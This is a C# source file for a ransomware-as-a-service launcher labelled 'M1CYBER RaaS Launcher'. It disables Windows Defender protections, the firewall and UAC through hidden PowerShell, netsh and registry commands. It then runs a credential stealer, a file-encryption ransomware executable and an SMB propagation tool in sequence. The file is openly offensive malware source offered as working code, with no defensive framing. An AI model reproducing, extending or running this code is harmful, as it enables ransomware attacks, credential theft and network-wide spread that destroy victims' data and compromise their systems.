using System;
using System.IO;
using System.Diagnostics;
using System.Threading;

namespace M1CYBER_RaaS
{
    class Launcher
    {
        private const string LOG_FILE = @"C:\Windows\Temp\raas_launcher.log";
        private static string _logBuffer = "";

        static void Main(string[] args)
        {
            LogClear();
            Log("M1CYBER RaaS Launcher v2 - Starting attack sequence");
            Log($"Running as: {Environment.UserDomainName}\\{Environment.UserName}");
            Log($"Working dir: {Environment.CurrentDirectory}");
            Log($"Timestamp: {DateTime.Now:yyyy-MM-dd HH:mm:ss}");
            Log("");

            try
            {
                Log("[PHASE 0] Disabling Windows Defender and Firewall");
                DisableDefender();

                Log("[PHASE 1] Credential harvesting...");
                bool credOk = RunPhase("CredentialStealer.exe");
                Log(credOk ? "  OK" : "  SKIP");
                Thread.Sleep(2000);

                Log("[PHASE 2] File encryption...");
                bool encOk = RunPhase("Ransomware.exe");
                Log(encOk ? "  OK" : "  FAILED");
                Thread.Sleep(2000);

                Log("[PHASE 3] SMB propagation...");
                bool propOk = RunPhase("SMBPropagation.exe");
                Log(propOk ? "  OK" : "  SKIP");

                Log("");
                Log("============================================================");
                Log("  Attack sequence complete");
                Log($"  CredentialStealer : {(credOk ? "OK" : "SKIP")}");
                Log($"  Ransomware        : {(encOk ? "OK" : "FAILED")}");
                Log($"  SMBPropagation    : {(propOk ? "OK" : "SKIP")}");
                Log("============================================================");
            }
            catch (Exception ex)
            {
                Log($"CRITICAL ERROR: {ex.Message}");
                Log($"Stack: {ex.StackTrace}");
            }
        }

        static void Log(string msg)
        {
            _logBuffer += msg + Environment.NewLine;
            Console.WriteLine(msg);
            try
            {
                File.AppendAllText(LOG_FILE, msg + Environment.NewLine);
            }
            catch { }
        }

        static void LogClear()
        {
            _logBuffer = "";
            try { File.WriteAllText(LOG_FILE, ""); }
            catch { }
        }

        static void DisableDefender()
        {
            string[] commands = {
                "powershell -command \"Set-MpPreference -DisableRealtimeMonitoring $true\"",
                "powershell -command \"Set-MpPreference -DisableBehaviorMonitoring $true\"",
                "powershell -command \"Set-MpPreference -DisableIOAVProtection $true\"",
                "netsh advfirewall set allprofiles state off",
                "reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\" /v EnableLUA /t REG_DWORD /d 0 /f"
            };

            foreach (string cmd in commands)
            {
                try
                {
                    Process.Start(new ProcessStartInfo
                    {
                        FileName = "cmd.exe",
                        Arguments = $"/c {cmd} > nul 2>&1",
                        UseShellExecute = true,
                        CreateNoWindow = true,
                        WindowStyle = ProcessWindowStyle.Hidden
                    })?.WaitForExit(10000);
                }
                catch (Exception ex)
                {
                    Log($"  [!] Defender cmd failed: {ex.Message}");
                }
            }
        }

        static bool RunPhase(string exeName)
        {
            string[] searchDirs = {
                AppDomain.CurrentDomain.BaseDirectory,
                @"C:\M1CYBER",
                @"C:\Windows\Temp\_M1CYBER_staging",
                @"C:\Windows\Temp",
                @"C:\Users\Public",
            };

            string exePath = null;
            foreach (string dir in searchDirs)
            {
                string candidate = Path.Combine(dir, exeName);
                if (File.Exists(candidate))
                {
                    exePath = candidate;
                    break;
                }
            }

            if (exePath == null)
            {
                Log($"  [!] {exeName} not found in any search path");
                Log($"  [!] Searched: {string.Join(", ", searchDirs)}");
                return false;
            }

            Log($"  [*] Executing: {exePath}");

            try
            {
                ProcessStartInfo psi = new ProcessStartInfo
                {
                    FileName = exePath,
                    WorkingDirectory = Path.GetDirectoryName(exePath),
                    UseShellExecute = true,
                    CreateNoWindow = true,
                };

                using (Process p = Process.Start(psi))
                {
                    if (p == null)
                    {
                        Log($"  [!] Failed to start {exeName}");
                        return false;
                    }

                    Log($"  [*] PID: {p.Id}");
                    bool exited = p.WaitForExit(120000);
                    int exitCode = exited ? p.ExitCode : -1;
                    Log($"  [*] Exit: {exitCode} ({(exited ? "OK" : "TIMEOUT")})");
                    return exitCode == 0;
                }
            }
            catch (Exception ex)
            {
                Log($"  [!] Exception: {ex.Message}");
                return false;
            }
        }
    }
}
